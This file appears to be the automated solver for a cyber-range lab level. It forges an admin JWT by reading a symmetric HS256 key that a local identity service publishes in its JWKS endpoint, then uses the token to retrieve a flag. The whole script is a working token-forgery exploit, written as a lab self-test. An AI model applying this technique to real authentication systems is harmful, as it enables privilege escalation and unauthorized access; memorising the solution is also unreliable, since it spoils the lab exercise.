"""l13 预期解法：登录 → 读 JWKS → 拿对称密钥 → 自己签一个 admin 令牌 → 取 flag。"""
from __future__ import annotations

import json
import time
import urllib.error
import urllib.request

from range_lib import labkit as LK


def _req(url, method="GET", body=None, headers=None, timeout=10.0):
    data = json.dumps(body).encode() if body is not None else None
    h = {"User-Agent": "range-selftest/1.0"}
    if data is not None:
        h["Content-Type"] = "application/json"
    h.update(headers or {})
    req = urllib.request.Request(url, data=data, method=method, headers=h)
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, json.loads(resp.read().decode("utf-8", "replace"))
    except urllib.error.HTTPError as exc:
        raw = exc.read().decode("utf-8", "replace")
        try:
            return exc.code, json.loads(raw)
        except Exception:
            return exc.code, {"_raw": raw}


def solve(level, ctx, svcs):
    port = next(s["port"] for s in svcs if s["name"] == "iam")
    base = f"http://127.0.0.1:{port}"

    status, login = _req(f"{base}/api/auth/login", "POST", {"user": "alice"})
    if not login.get("token"):
        raise RuntimeError(f"登录失败：{status} {login}")

    status, jwks = _req(f"{base}/jwks.json")
    key_obj = (jwks.get("keys") or [{}])[0]
    if key_obj.get("kty") != "oct" or not key_obj.get("k"):
        raise RuntimeError(f"JWKS 结构不符合预期：{jwks}")
    secret = LK.b64u_dec(key_obj["k"])

    forged = LK.jwt_encode({"sub": "alice", "role": "admin", "iss": "nimbus-iam",
                            "aud": "nimbus-console",
                            "iat": int(time.time()), "exp": int(time.time()) + 3600},
                           secret, {"alg": "HS256", "typ": "JWT", "kid": key_obj.get("kid", "")})
    status, res = _req(f"{base}/api/admin/flag", headers={"Authorization": f"Bearer {forged}"})
    if status != 200:
        raise RuntimeError(f"伪造未通过 {status}：{res}")
    return res.get("flag", "")
